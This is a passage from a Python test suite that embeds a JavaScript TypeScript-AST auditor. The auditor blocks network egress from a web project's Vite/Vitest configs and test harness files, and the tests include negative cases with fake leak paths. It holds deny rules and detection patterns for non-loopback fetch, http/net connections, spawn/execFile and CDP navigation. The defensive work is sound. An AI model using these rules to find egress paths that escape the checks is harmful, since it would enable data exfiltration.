        const k = prop.name.text
        if (k === 'plugins') {
          const arr = unwrap(prop.initializer)
          if (!ts.isArrayLiteralExpression(arr) || !arr.elements.every(el => ts.isCallExpression(el) && ts.isIdentifier(el.expression) && symOf(el.expression) === reactSym && el.arguments.length === 0))
            out.push(`${ln()}: plugins must be [react()] with 0 args`)
        } else if (mode === 'vite' && k === 'server') {
          const srv = unwrap(prop.initializer)
          if (!ts.isObjectLiteralExpression(srv)) { out.push(`${ln()}: server must be object literal`); continue }
          for (const sp of srv.properties) {
            if (!ts.isPropertyAssignment(sp) || !ts.isIdentifier(sp.name) || sp.name.text !== 'proxy' || !ts.isObjectLiteralExpression(unwrap(sp.initializer))) { out.push(`${ln()}: unapproved server option`); continue }
            for (const pp of unwrap(sp.initializer).properties) {
              if (!ts.isPropertyAssignment(pp)) { out.push(`${ln()}: invalid proxy entry`); continue }
              const pk = ts.isStringLiteral(pp.name) ? pp.name.text : null, pv = cstr(pp.initializer)
              if (!pk?.startsWith('/api') || pv === null || !isStrictLoopback(pv)) out.push(`${ln()}: proxy must map /api* to strict loopback literal`)
            }
          }
        } else if (mode === 'vitest' && k === 'envDir') {
          if (unwrap(prop.initializer).kind !== ts.SyntaxKind.FalseKeyword) out.push(`${ln()}: vitest envDir must be false`)
        } else if (mode === 'vitest' && k === 'cacheDir') {
          const cd = cstr(prop.initializer)
          if (cd === null || cd.includes('..') || hasExtUrl(cd)) out.push(`${ln()}: vitest cacheDir must be local relative literal`)
        } else if (mode === 'vitest' && k === 'css') {
          const co = unwrap(prop.initializer)
          const pProp = ts.isObjectLiteralExpression(co) && co.properties.length === 1 && ts.isPropertyAssignment(co.properties[0]) && ts.isIdentifier(co.properties[0].name) && co.properties[0].name.text === 'postcss' ? unwrap(co.properties[0].initializer) : null
          const plProp = pProp && ts.isObjectLiteralExpression(pProp) && pProp.properties.length === 1 && ts.isPropertyAssignment(pProp.properties[0]) && ts.isIdentifier(pProp.properties[0].name) && pProp.properties[0].name.text === 'plugins' ? unwrap(pProp.properties[0].initializer) : null
          if (!plProp || !ts.isArrayLiteralExpression(plProp) || plProp.elements.length !== 0) out.push(`${ln()}: vitest css must be { postcss: { plugins: [] } }`)
        } else if (mode === 'vitest' && k === 'test') {
          const to = unwrap(prop.initializer)
          if (!ts.isObjectLiteralExpression(to)) { out.push(`${ln()}: vitest test must be object literal`); continue }
          for (const tp of to.properties) {
            if (!ts.isPropertyAssignment(tp) || !ts.isIdentifier(tp.name)) { out.push(`${ln()}: non-plain property in vitest test`); continue }
            const tk = tp.name.text, tv = unwrap(tp.initializer)
            if (tk === 'environment') { if (cstr(tv) !== 'jsdom') out.push(`${ln()}: vitest test.environment must be 'jsdom'`) }
            else if (tk === 'globals') { if (tv.kind !== ts.SyntaxKind.TrueKeyword && tv.kind !== ts.SyntaxKind.FalseKeyword) out.push(`${ln()}: vitest test.globals must be boolean`) }
            else if (tk === 'include') { if (!ts.isArrayLiteralExpression(tv) || !tv.elements.every(el => { const s = cstr(el); return s !== null && s.startsWith('src/') && !s.includes('..') && !hasExtUrl(s) })) out.push(`${ln()}: vitest test.include must be src/... literals`) }
            else if (tk === 'css') {
              const inc = ts.isObjectLiteralExpression(tv) && tv.properties.length === 1 && ts.isPropertyAssignment(tv.properties[0]) && ts.isIdentifier(tv.properties[0].name) && tv.properties[0].name.text === 'include' ? unwrap(tv.properties[0].initializer) : null
              if (!inc || !ts.isArrayLiteralExpression(inc) || !inc.elements.every(el => ts.isRegularExpressionLiteral(unwrap(el)) || (cstr(el) !== null && !hasExtUrl(cstr(el))))) out.push(`${ln()}: unapproved vitest test.css`)
            } else out.push(`${ln()}: unapproved vitest test key ${tk}`)
          }
        } else {
          out.push(`${ln()}: unapproved ${mode} defineConfig key ${k}`)
        }
      }
    }
  })
  if (!sawDefault) out.push(`${file}: missing export default defineConfig(...)`)
}

function auditHarness(file, text, out, exportedComponents) {
  const { sf, checker, error } = bind(file, text); if (error) { out.push(error); return }
  const symOf = n => checker.getSymbolAtLocation(n)
  const isChromium = file === 'web/src/a11y.chromium.mjs'
  const reassigned = new Set(), mutatedObjs = new Set(), mutatedProps = new Map()
  const pathToFileUrlSyms = new Set(), fileUrlToPathSyms = new Set(), spawnSyms = new Set(), execFileSyms = new Set(), promisifySyms = new Set(), routerSyms = new Set(), fixtureReadSyms = new Set()
  const recordPropMut = (sym, prop) => {
    if (!sym) return
    mutatedObjs.add(sym)
    let m = mutatedProps.get(sym); if (!m) { m = new Set(); mutatedProps.set(sym, m) }
    m.add(prop)
  }
  visit(sf, n => {
    if (ts.isImportDeclaration(n) && ts.isStringLiteral(n.moduleSpecifier) && n.importClause?.namedBindings && ts.isNamedImports(n.importClause.namedBindings)) {
      const sp = n.moduleSpecifier.text
      for (const el of n.importClause.namedBindings.elements) {
        const orig = (el.propertyName ?? el.name).text, s = symOf(el.name)
        if (!s) continue
        if (sp === 'node:url' && orig === 'pathToFileURL') pathToFileUrlSyms.add(s)
        if (sp === 'node:url' && orig === 'fileURLToPath') fileUrlToPathSyms.add(s)
        if (sp === 'node:child_process' && orig === 'spawn') spawnSyms.add(s)
        if (sp === 'node:child_process' && orig === 'execFile') execFileSyms.add(s)
        if (sp === 'node:util' && orig === 'promisify') promisifySyms.add(s)
        if (sp === './router' && orig === 'router') routerSyms.add(s)
        if (sp === './a11y.fixtures' && (orig === 'CONSOLE_READS' || orig === 'SELECTED_CONSOLE_READS')) fixtureReadSyms.add(s)
      }
    }
    if (ts.isVariableDeclaration(n) && ts.isIdentifier(n.name) && n.initializer && ts.isCallExpression(unwrap(n.initializer))) {
      const c = unwrap(n.initializer)
      if (ts.isIdentifier(c.expression) && promisifySyms.has(symOf(c.expression)) && c.arguments.length === 1 && ts.isIdentifier(unwrap(c.arguments[0])) && execFileSyms.has(symOf(unwrap(c.arguments[0])))) {
        const s = symOf(n.name); if (s) execFileSyms.add(s)
      }
    }
    if (ts.isBinaryExpression(n) && isAssignOp(n.operatorToken.kind)) {
      collectLhsSyms(n.left, symOf, reassigned)
      let base = unwrap(n.left)
      const props = []
      let hasElem = false
      while (ts.isPropertyAccessExpression(base) || ts.isElementAccessExpression(base)) {
        if (ts.isPropertyAccessExpression(base)) props.push(base.name.text)
        else hasElem = true
        base = unwrap(base.expression)
      }
      if (ts.isIdentifier(base)) {
        const ms = symOf(base)
        if (hasElem) recordPropMut(ms, '*')
        for (const p of props) recordPropMut(ms, p)
      }
    }
    if ((ts.isPrefixUnaryExpression(n) || ts.isPostfixUnaryExpression(n)) && (n.operator === ts.SyntaxKind.PlusPlusToken || n.operator === ts.SyntaxKind.MinusMinusToken)) {
      collectLhsSyms(n.operand, symOf, reassigned)
      let base = unwrap(n.operand)
      const props = []
      while (ts.isPropertyAccessExpression(base)) { props.push(base.name.text); base = unwrap(base.expression) }
      if (ts.isIdentifier(base)) for (const p of props) recordPropMut(symOf(base), p)
    }
    if ((ts.isForInStatement(n) || ts.isForOfStatement(n)) && !ts.isVariableDeclarationList(n.initializer)) collectLhsSyms(n.initializer, symOf, reassigned)
    if (ts.isCallExpression(n) && ts.isPropertyAccessExpression(n.expression) && n.expression.name.text === 'assign' && n.arguments[0] && ts.isIdentifier(unwrap(n.arguments[0]))) {
      recordPropMut(symOf(unwrap(n.arguments[0])), '*')
    }
    if (ts.isCallExpression(n) && ts.isPropertyAccessExpression(n.expression) && /^(?:push|unshift|splice|fill|copyWithin)$/.test(n.expression.name.text) && ts.isIdentifier(unwrap(n.expression.expression))) {
      recordPropMut(symOf(unwrap(n.expression.expression)), '*')
    }
  })
  const dynTaint = buildDynElemTaint(sf, symOf, e => isSafePureDataOwnElem(e, sf, symOf, reassigned, mutatedObjs, mutatedProps))
  const isNullProtoDict = makeNullProtoChecker(sf, symOf, reassigned)
  const isSafeFileUrlSym = s => {
    const d = s?.declarations?.length === 1 ? s.declarations[0] : null
    return !!d && ts.isVariableDeclaration(d) && !!(d.parent.flags & ts.NodeFlags.Const) && !reassigned.has(s) && isSafeFileUrl(d.initializer)
  }
  const isSafeFileUrl = e => {
    e = unwrap(e); if (!e) return false
    if (ts.isPropertyAccessExpression(e) && e.name.text === 'href' && ts.isCallExpression(e.expression) && ts.isIdentifier(e.expression.expression) && pathToFileUrlSyms.has(symOf(e.expression.expression))) return true
    if (ts.isIdentifier(e)) return isSafeFileUrlSym(symOf(e))
    return false
  }
  const isSafeSpawnCall = n => {
    if (!isChromium || n.arguments.length < 2 || n.arguments.length > 3) return false
    const cmd = unwrap(n.arguments[0]), argsArr = unwrap(n.arguments[1]), opts = n.arguments[2] ? unwrap(n.arguments[2]) : null
    if (!cmd || !ts.isIdentifier(cmd) || cmd.text !== 'command') return false
    if (!argsArr || !ts.isArrayLiteralExpression(argsArr)) return false
    if (opts && (!ts.isObjectLiteralExpression(opts) || !opts.properties.every(p => ts.isPropertyAssignment(p) && ts.isIdentifier(p.name) && /^(?:env|stdio|detached)$/.test(p.name.text)))) return false
    if (argsArr.elements.length === 1 && cstr(argsArr.elements[0]) === '--version') return true
    const lits = argsArr.elements.map(el => ts.isSpreadElement(el) ? null : cstr(el))
    const allElementsAllowed = argsArr.elements.every(el => {
      if (ts.isSpreadElement(el)) return el.expression.getText(sf) === 'chromiumPlatformArguments()'
      const s = cstr(el)
      if (s !== null) return ALLOWED_CHROMIUM_SPAWN_FLAGS.has(s)
      const u = unwrap(el)
      return ts.isTemplateExpression(u) && u.head.text === '--user-data-dir=' && u.templateSpans.length === 1
        && u.templateSpans[0].literal.text === '' && u.templateSpans[0].expression.getText(sf) === "join(directory, 'profile')"
    })
    return allElementsAllowed && lits[0] === '--headless' && lits.includes('--host-resolver-rules=MAP * ~NOTFOUND')
      && lits.includes('--disable-background-networking') && lits[lits.length - 1] === 'about:blank'
  }
  const isSafeExecFileCall = n => {
    if (!isChromium || n.arguments.length < 2 || n.arguments.length > 3) return false
    const cmd = unwrap(n.arguments[0]), argsArr = unwrap(n.arguments[1]), opts = n.arguments[2] ? unwrap(n.arguments[2]) : null
    if (!cmd || cmd.getText(sf) !== 'process.execPath') return false
    if (!argsArr || !ts.isArrayLiteralExpression(argsArr) || argsArr.elements.length !== 2) return false
    const arg0 = unwrap(argsArr.elements[0])
    const okArg0 = ts.isCallExpression(arg0) && ts.isIdentifier(arg0.expression) && fileUrlToPathSyms.has(symOf(arg0.expression))
      && arg0.arguments.length === 1 && arg0.arguments[0].getText(sf) === 'import.meta.url'
    if (!okArg0 || cstr(argsArr.elements[1]) !== '--browser-document') return false
    if (opts && (!ts.isObjectLiteralExpression(opts) || !opts.properties.every(p => ts.isPropertyAssignment(p) && ts.isIdentifier(p.name) && /^(?:cwd|env|timeout|maxBuffer)$/.test(p.name.text)))) return false
    return true
  }
  const isImportedFixtureHasOwnElem = n => {
    if (file !== 'web/src/a11y.browser.fixture.ts') return false
    const obj = unwrap(n.expression); if (!ts.isIdentifier(obj) || !fixtureReadSyms.has(symOf(obj))) return false
    const s = symOf(obj), keyExpr = unwrap(n.argumentExpression)
    if (!isPurePropChain(keyExpr)) return false
    const keyText = keyExpr.getText(sf)
    for (let cur = n; cur?.parent; cur = cur.parent) {
      if (ts.isIfStatement(cur.parent) && cur.parent.thenStatement === cur && hasOwnConjunct(cur.parent.expression, s, keyText, sf, symOf)) return true
    }
    return false
  }
  visit(sf, n => {
    const ln = () => `${file}:${lineOf(sf, n)}`
    if (ts.isNamespaceImport(n)) out.push(`${ln()}: namespace import forbidden in harness`)
    if (ts.isExportDeclaration(n) && n.moduleSpecifier) out.push(`${ln()}: re-export with moduleSpecifier forbidden in harness`)
    if (ts.isImportDeclaration(n) && ts.isStringLiteral(n.moduleSpecifier)) {
      const sp = n.moduleSpecifier.text
      if (isChromium) {
        if (!HARNESS_CHROMIUM_IMPORTS.has(sp)) out.push(`${ln()}: unapproved import ${sp} in a11y.chromium.mjs`)
        if (sp === 'node:child_process') {
          const nb = n.importClause?.namedBindings
          if (!nb || !ts.isNamedImports(nb) || !nb.elements.every(el => { const o = (el.propertyName ?? el.name).text; return o === 'spawn' || o === 'execFile' }))
            out.push(`${ln()}: node:child_process may only import spawn/execFile`)
        }
        if (sp === 'node:util') {
          const nb = n.importClause?.namedBindings
          if (!nb || !ts.isNamedImports(nb) || !nb.elements.every(el => (el.propertyName ?? el.name).text === 'promisify'))
            out.push(`${ln()}: node:util may only import promisify`)
        }
      } else if (sp.startsWith('.')) {
        if (hasSkipDirRelImport(sp) || /\.test(?:\.[^/]+)?$/.test(sp.split('?')[0]) || sp.includes('../..') || (sp.startsWith('..') && sp !== '../index.html?raw'))
          out.push(`${ln()}: unapproved relative import ${sp} in harness`)
      } else if (!HARNESS_BROWSER_IMPORTS.has(sp)) {
        out.push(`${ln()}: unapproved import ${sp} in harness`)
      }
    }
    if (ts.isCallExpression(n) && ts.isIdentifier(n.expression) && n.expression.text === 'require') out.push(`${ln()}: require() forbidden in harness`)
    if (ts.isCallExpression(n) && n.expression.kind === ts.SyntaxKind.ImportKeyword) {
      const mod = cstr(n.arguments[0])
      const okDyn = (isChromium && mod !== null && HARNESS_ALLOWED_DYN_IMPORTS.has(mod))
        || (file === 'web/src/a11y.browser.fixture.ts' && mod === './main')
      if (!okDyn) out.push(`${ln()}: unapproved dynamic import in harness`)
    }
    if (ts.isIdentifier(n)) {
      const p = n.parent, s = symOf(n)
      const isNonValue = ts.isTypeReferenceNode(p) || ts.isTypeQueryNode(p) || ts.isPropertySignature(p)
        || (ts.isPropertyAssignment(p) && p.name === n) || (ts.isPropertyAccessExpression(p) && p.name === n)
        || (ts.isImportSpecifier(p) && p.name === n) || (ts.isImportClause(p) && p.name === n)
      if (!isNonValue && n.text === 'require') out.push(`${ln()}: require forbidden in harness`)
      if (!isNonValue && n.text === 'fetch' && !(ts.isCallExpression(p) && p.expression === n)) out.push(`${ln()}: aliasing fetch forbidden in harness`)
      if (!isNonValue && HARNESS_BAN_IDS.has(n.text)) out.push(`${ln()}: banned id ${n.text} in harness`)
      if (!isNonValue && spawnSyms.has(s) && !(ts.isCallExpression(p) && p.expression === n)) out.push(`${ln()}: aliasing spawn forbidden in harness`)
      if (!isNonValue && execFileSyms.has(s)) {
        const okUse = (ts.isCallExpression(p) && p.expression === n)
          || (ts.isCallExpression(p) && p.arguments[0] === n && ts.isIdentifier(p.expression) && promisifySyms.has(symOf(p.expression)))
          || (ts.isVariableDeclaration(p) && p.name === n)
        if (!okUse) out.push(`${ln()}: aliasing execFile forbidden in harness`)
      }
      if (isChromium && ts.isIdentifier(n) && (n.text === 'session' || n.text === 'send')) {
        const isAliasInit = (ts.isVariableDeclaration(p) && unwrap(p.initializer) === n)
          || (ts.isBinaryExpression(p) && isAssignOp(p.operatorToken.kind) && unwrap(p.right) === n)
        if (isAliasInit) out.push(`${ln()}: aliasing CDP ${n.text} forbidden`)
      }
      if (!isNonValue && n.text === 'globalThis') {
        const okSpy = file === 'web/src/FrontDoor.fixture.tsx' && ts.isCallExpression(p) && p.arguments[0] === n && cstr(p.arguments[1]) === 'fetch'
          && ts.isPropertyAccessExpression(p.expression) && p.expression.name.text === 'spyOn'
        if (!okSpy) out.push(`${ln()}: disallowed globalThis access in harness`)
      }
    }
    if (ts.isPropertyAccessExpression(n)) {
      const pr = n.name.text
      const okObjAssign = file === 'web/src/a11y.server.fixture.ts' && pr === 'assign'
        && isUnshadowedObject(n.expression, sf, symOf)
        && ts.isCallExpression(n.parent) && n.parent.expression === n && n.parent.arguments.length === 2
        && ts.isIdentifier(unwrap(n.parent.arguments[0])) && unwrap(n.parent.arguments[0]).text === 'window'
        && ts.isObjectLiteralExpression(unwrap(n.parent.arguments[1]))
        && unwrap(n.parent.arguments[1]).properties.length === 1
        && ts.isShorthandPropertyAssignment(unwrap(n.parent.arguments[1]).properties[0])
        && unwrap(n.parent.arguments[1]).properties[0].name.text === 'auditServerPage'
      const okStrReplace = pr === 'replace' && ts.isCallExpression(n.parent) && n.parent.expression === n && n.parent.arguments.length === 2
        && isStrExpr(n.expression, sf, symOf, reassigned, file)
        && (ts.isRegularExpressionLiteral(unwrap(n.parent.arguments[0])) || cstr(n.parent.arguments[0]) !== null || ts.isIdentifier(unwrap(n.parent.arguments[0])))
      const okWinFetchMock = file === 'web/src/a11y.browser.fixture.ts' && pr === 'fetch'
        && ts.isIdentifier(n.expression) && n.expression.text === 'window'
        && ts.isBinaryExpression(n.parent) && n.parent.operatorToken.kind === ts.SyntaxKind.EqualsToken && unwrap(n.parent.left) === n
        && (ts.isArrowFunction(unwrap(n.parent.right)) || ts.isFunctionExpression(unwrap(n.parent.right)))
      const okBrowserRouterNav = file === 'web/src/a11y.browser.fixture.ts' && pr === 'navigate'
        && ts.isIdentifier(n.expression) && routerSyms.has(symOf(n.expression))
      const okInputValDesc = file === 'web/src/a11y.browser.fixture.ts' && pr === 'getOwnPropertyDescriptor'
        && isUnshadowedObject(n.expression, sf, symOf) && ts.isCallExpression(n.parent) && n.parent.expression === n
        && n.parent.arguments.length === 2 && cstr(n.parent.arguments[1]) === 'value'
      const okHarnessWinLoc = pr === 'location' && ts.isIdentifier(n.expression) && n.expression.text === 'window' && !symOf(n.expression)?.declarations?.length
        && ts.isPropertyAccessExpression(n.parent) && n.parent.expression === n && HARNESS_LOC_READS.has(n.parent.name.text)
        && !(ts.isBinaryExpression(n.parent.parent) && isAssignOp(n.parent.parent.operatorToken.kind) && unwrap(n.parent.parent.left) === n.parent)
      if (HARNESS_BAN_IDS.has(pr) || (HARNESS_BAN_PROPS.has(pr) && !okObjAssign && !okStrReplace && !okWinFetchMock && !okBrowserRouterNav && !okInputValDesc && !okHarnessWinLoc))
        out.push(`${ln()}: banned member .${pr} in harness`)
    }
    if (ts.isBinaryExpression(n) && isAssignOp(n.operatorToken.kind)) {
      const lhs = unwrap(n.left)
      const isBadWrite = (ts.isIdentifier(lhs) && lhs.text === 'location')
        || (ts.isPropertyAccessExpression(lhs) && BAN_WRITE_PROPS.has(lhs.name.text))
        || (ts.isElementAccessExpression(lhs) && (BAN_WRITE_PROPS.has(cstr(lhs.argumentExpression) ?? '') || (isNonNumElem(lhs) && !isNullProtoDict(lhs.expression))))
      if (isBadWrite) out.push(`${ln()}: forbidden sink property assignment in harness`)
    }
    if (ts.isNewExpression(n)) {
      const c = n.expression.getText(sf)
      if (c === 'Image' || c.endsWith('.Image')) out.push(`${ln()}: new Image() forbidden in harness`)
      checkDynElemCallOrNew(n, dynTaint, ln, out)
    }
    if (ts.isElementAccessExpression(n)) {
      const k = cstr(n.argumentExpression), base = unwrap(n.expression), idx = unwrap(n.argumentExpression)
      const bIsHost = ts.isIdentifier(base) && HARNESS_HOSTS.has(base.text)
      const bIsFn = isFnOrAnyBase(base, sf, symOf)
      const okEnvRead = isChromium && ts.isIdentifier(base) && base.text === 'env' && ts.isIdentifier(idx) && idx.text === 'variableName'
      const okRouterRoutes = file === 'web/src/a11y.browser.fixture.ts' && ts.isPropertyAccessExpression(base) && base.name.text === 'routesById' && ts.isIdentifier(base.expression) && routerSyms.has(symOf(base.expression))
      const okElem = !bIsHost && !bIsFn && !(k !== null && BAN_KEYS.has(k)) && (
        (k !== null && !BAN_KEYS.has(k))
        || isNumericIdx(idx, sf, symOf, reassigned)
        || isNullProtoDict(base)
        || isSafePureDataOwnElem(n, sf, symOf, reassigned, mutatedObjs, mutatedProps)
        || isSafeLiteralArrayEveryParam(idx, sf, symOf, mutatedObjs)
        || isSafeLiteralForOfVar(idx, sf, symOf, reassigned)
        || okEnvRead
        || okRouterRoutes
        || isImportedFixtureHasOwnElem(n)
      )
      if (!okElem) out.push(`${ln()}: disallowed element access in harness`)
    }
    if (ts.isJsxOpeningElement(n) || ts.isJsxSelfClosingElement(n)) {
      const tt = n.tagName.getText(sf), isInt = ts.isIdentifier(n.tagName) && /^[a-z]/.test(tt)
      if (!ts.isIdentifier(n.tagName)) { if (!OK_JSX.has(tt)) out.push(`${ln()}: unapproved JSX <${tt}> in harness`) }
      else if (isInt) { if (BAN_JSX.has(tt.toLowerCase())) out.push(`${ln()}: banned JSX <${tt}> in harness`) }
      else if (!isApprovedUpperJsxTag(n.tagName, file, sf, symOf, reassigned, exportedComponents)) {
        out.push(`${ln()}: dynamic/non-component JSX tag <${tt}> forbidden in harness`)
      }
      for (const a of n.attributes.properties) {
        if (ts.isJsxSpreadAttribute(a)) out.push(`${ln()}: JSX spread forbidden on <${tt}> in harness`)
        if (ts.isJsxAttribute(a)) {
          const an = (ts.isIdentifier(a.name) ? a.name.text : a.name.getText(sf)).toLowerCase()
          if (BAN_JSX_ATTRS.has(an)) out.push(`${ln()}: JSX ${an} forbidden in harness`)
          else if (URL_JSX_ATTRS.has(an)) {
            const v = a.initializer && (ts.isStringLiteral(a.initializer) ? a.initializer : ts.isJsxExpression(a.initializer) ? a.initializer.expression : null)
            const cs = cstr(v)
            if (cs === null || (!okHrefLit(cs) && !isStrictLoopback(cs))) out.push(`${ln()}: unsafe JSX ${an} URL in harness`)
          }
        }
      }
    }
    if (ts.isBindingElement(n)) {
      const k = bindingKey(n, sf)
      if (k === null || BAN_KEYS.has(k)) out.push(`${ln()}: banned destructuring in harness`)
    }
    if (ts.isStringLiteral(n) || ts.isNoSubstitutionTemplateLiteral(n)) {
      const okCsp = isChromium && n.text === ALLOWED_BROWSER_CSP
      const okScriptEsc = isChromium && n.text === '<\\/script' && ts.isCallExpression(n.parent) && ts.isPropertyAccessExpression(n.parent.expression) && n.parent.expression.name.text === 'replace'
      if (hasExtUrl(n.text) && !isStrictLoopback(n.text) && !(isChromium && CDP_WILD.has(n.text) && isBlockedWildcard(n, sf)) && !okCsp && !okScriptEsc) out.push(`${ln()}: non-loopback URL`)
    } else if (ts.isTemplateExpression(n) || (ts.isBinaryExpression(n) && n.operatorToken.kind === ts.SyntaxKind.PlusToken)) {
      const f = foldText(n) ?? ''
      if (hasExtUrl(f)) out.push(`${ln()}: dynamic URL expression in harness`)
    }
    if (ts.isCallExpression(n)) {
      const c = n.expression, ct = c.getText(sf)
      if (ts.isIdentifier(c) && spawnSyms.has(symOf(c)) && !isSafeSpawnCall(n)) out.push(`${ln()}: unapproved spawn() arguments/options`)
      if (ts.isIdentifier(c) && execFileSyms.has(symOf(c)) && !isSafeExecFileCall(n)) out.push(`${ln()}: unapproved execFile() arguments/options`)
      if ((ts.isIdentifier(c) && c.text === 'fetch') || (ts.isPropertyAccessExpression(c) && /^(?:fetch|request|get|connect|createConnection)$/.test(c.name.text) && /^(?:http|https|net|tls|window|globalThis)$/.test(c.expression.getText(sf)))) {
        const u = cstr(n.arguments[0])
        if (u === null || !isStrictLoopback(u)) out.push(`${ln()}: harness ${ct}() must use strict static loopback literal`)
      }
      const cdpMethod = resolveConstStr(n.arguments[0], symOf, reassigned)
      if (cdpMethod === 'Page.navigate') {
        const obj = unwrap(n.arguments[1])
        const urlProp = obj && ts.isObjectLiteralExpression(obj) ? obj.properties.find(p => (ts.isPropertyAssignment(p) || ts.isShorthandPropertyAssignment(p)) && p.name.getText(sf) === 'url') : null
        const okShort = urlProp && ts.isShorthandPropertyAssignment(urlProp) && isSafeFileUrlSym(checker.getShorthandAssignmentValueSymbol(urlProp))
        const urlExpr = urlProp && ts.isPropertyAssignment(urlProp) ? urlProp.initializer : null
        const uLit = cstr(urlExpr)
        if (!okShort && !isSafeFileUrl(urlExpr) && !(uLit !== null && isStrictLoopback(uLit))) out.push(`${ln()}: Page.navigate must target pathToFileURL or static loopback`)
      } else if (cdpMethod === 'Target.createTarget') {
        const obj = unwrap(n.arguments[1])
        const urlProp = obj && ts.isObjectLiteralExpression(obj) ? obj.properties.find(p => ts.isPropertyAssignment(p) && p.name.getText(sf) === 'url') : null
        if (!urlProp || cstr(urlProp.initializer) !== 'about:blank') out.push(`${ln()}: Target.createTarget must target about:blank`)
      }
      if (isChromium && ts.isIdentifier(c) && (c.text === 'session' || c.text === 'send')) {
        const okForward = c.text === 'send' && ts.isIdentifier(n.arguments[0]) && n.arguments[0].text === 'method'
        if (cdpMethod === null && !okForward) out.push(`${ln()}: dynamic CDP method name forbidden`)
      }
      checkDynElemCallOrNew(n, dynTaint, ln, out)
      checkJoinOrConcatUrl(n, symOf, ln, out)
    }
  })
}

const out = []
const exportedComponents = buildExportedComponentTable(P.shipped)
for (const [f, t] of Object.entries(P.vite || {})) auditConfig(f, t, 'vite', out)
for (const [f, t] of Object.entries(P.vitest || {})) auditConfig(f, t, 'vitest', out)
for (const [f, t] of Object.entries(P.shipped || {})) auditShipped(f, t, out, exportedComponents)
for (const [f, t] of Object.entries(P.harness || {})) auditHarness(f, t, out, exportedComponents)
process.stdout.write(JSON.stringify({ findings: out }))
"""


def audit_ts_files(*, shipped=None, harness=None, vite=None, vitest=None) -> list[str]:
    node = shutil.which("node")
    if node is None:
        raise RuntimeError("node is required to run TypeScript AST egress audit")
    payload = {
        "config": {
            "harnessFiles": sorted(AUDITED_HARNESS_FILES), "allowedShippedExternalImports": sorted(ALLOWED_SHIPPED_EXTERNAL_IMPORTS),
            "allowedNonIdJsxTags": sorted(ALLOWED_NON_ID_JSX_TAGS), "allowedCreateElementTags": sorted(ALLOWED_CREATE_ELEMENT_TAGS),
        },
        "shipped": shipped or {}, "harness": harness or {}, "vite": vite or {}, "vitest": vitest or {},
    }
    proc = subprocess.run([node, "-e", _TS_AUDIT_JS], cwd=WEB, input=json.dumps(payload), capture_output=True, text=True, encoding="utf-8", check=True, timeout=30)
    return json.loads(proc.stdout)["findings"]


def _walk_web_files(root: pathlib.Path, suffixes: tuple[str, ...] | None = None, *, base: pathlib.Path | None = None) -> list[pathlib.Path]:
    web_root = WEB if base is None else base
    out: list[pathlib.Path] = []
    for p in sorted(root.rglob("*")):
        if not p.is_file():
            continue
        rel_parts = p.relative_to(web_root).parts
        if rel_parts and rel_parts[0] in SKIP_DIRS:
            continue
        if suffixes is None or p.name.endswith(suffixes):
            out.append(p)
    return out


class TestWebEgressLiveTree(unittest.TestCase):
    def test_layer1_inventory_package_configs_and_json_closed_positive(self):
        all_rels = [p.relative_to(REPO).as_posix() for p in _walk_web_files(WEB)]
        self.assertEqual(audit_web_inventory(all_rels), [])
        tracked_skip = subprocess.run(
            ["git", "ls-files", "--", "web/dist", "web/.cache", "web/node_modules"],
            cwd=REPO, capture_output=True, text=True, encoding="utf-8", check=True,
        ).stdout
        self.assertEqual(tracked_skip, "", f"tracked files under web skip dirs: {tracked_skip!r}")
        pkg_text = (WEB / "package.json").read_text(encoding="utf-8")
        lock_text = (WEB / "package-lock.json").read_text(encoding="utf-8")
        self.assertEqual(audit_package_json(pkg_text), [])
        self.assertEqual(audit_package_lock_json(lock_text, pkg_text), [])
        self.assertEqual(audit_tsconfig_json((WEB / "tsconfig.json").read_text(encoding="utf-8")), [])
        json_files = _walk_web_files(WEB_SRC, (".json",))
        self.assertGreaterEqual(len(json_files), 2)
        for path in json_files:
            rel = path.relative_to(REPO).as_posix()
            self.assertEqual(audit_json_asset(path.read_text(encoding="utf-8"), rel), [], rel)
        self.assertEqual(audit_ts_files(
            vite={"web/vite.config.ts": (WEB / "vite.config.ts").read_text(encoding="utf-8")},
            vitest={"web/vitest.config.ts": (WEB / "vitest.config.ts").read_text(encoding="utf-8")},
        ), [])

    def test_layer2_all_web_html_files_closed_positive(self):
        html_files = _walk_web_files(WEB, (".html", ".htm"))
        self.assertIn("web/index.html", [p.relative_to(REPO).as_posix() for p in html_files])
        self.assertEqual([f for p in html_files for f in audit_html(p.read_text(encoding="utf-8"), p.relative_to(REPO).as_posix())], [])

    def test_layer3_all_web_css_files_closed_positive(self):
        css_files = _walk_web_files(WEB, (".css",))
        rels = [p.relative_to(REPO).as_posix() for p in css_files]
        self.assertGreaterEqual(len(rels), 3)
        self.assertIn("web/src/tokens.css", rels)
        self.assertEqual([f for p in css_files for f in audit_css(p.read_text(encoding="utf-8"), p.relative_to(REPO).as_posix())], [])

    def test_layer4_all_web_ts_shipped_and_harness_files_closed_positive(self):
        shipped, harness = {}, {}
        for path in _walk_web_files(WEB_SRC, TS_SUFFIXES):
            if ".test." not in path.name:
                rel = path.relative_to(REPO).as_posix()
                (harness if rel in AUDITED_HARNESS_FILES else shipped)[rel] = path.read_text(encoding="utf-8")
        self.assertTrue(CORE_HARNESS_FILES <= frozenset(harness) <= AUDITED_HARNESS_FILES, sorted(harness))
        self.assertGreaterEqual(len(shipped), 15)
        self.assertEqual(audit_ts_files(shipped=shipped, harness=harness), [])


class TestWebEgressRedFirstNegativeWitnesses(unittest.TestCase):
    def test_layer1_inventory_package_semver_and_vite_bypasses_fail_closed(self):
        for bad_path in (
            "web/public/leak.js", "web/public/p.svg", "web/sub/package.json", "web/.npmrc", "web/postcss.config.js",
            "web/src/dist/evil.ts", "web/src/.cache/leak.ts", "web/src/node_modules/evil/index.js",
        ):
            with self.subTest(bad_path):
                self.assertTrue(audit_web_inventory([bad_path]), bad_path)
        with tempfile.TemporaryDirectory() as tmp:
            fake_web = pathlib.Path(tmp) / "web"
            (fake_web / "dist").mkdir(parents=True)
            (fake_web / "dist" / "ok.js").write_text("1", encoding="utf-8")
            (fake_web / "src" / "dist").mkdir(parents=True)
            (fake_web / "src" / "dist" / "hidden.ts").write_text("export const x = 1", encoding="utf-8")
            (fake_web / "src" / "node_modules" / "x").mkdir(parents=True)
            (fake_web / "src" / "node_modules" / "x" / "leak.js").write_text("1", encoding="utf-8")
            walked = [p.relative_to(fake_web).as_posix() for p in _walk_web_files(fake_web, base=fake_web)]
            self.assertNotIn("dist/ok.js", walked)
            self.assertIn("src/dist/hidden.ts", walked)
            self.assertIn("src/node_modules/x/leak.js", walked)
        base_pkg = json.loads((WEB / "package.json").read_text(encoding="utf-8"))
        for label, mutate in (
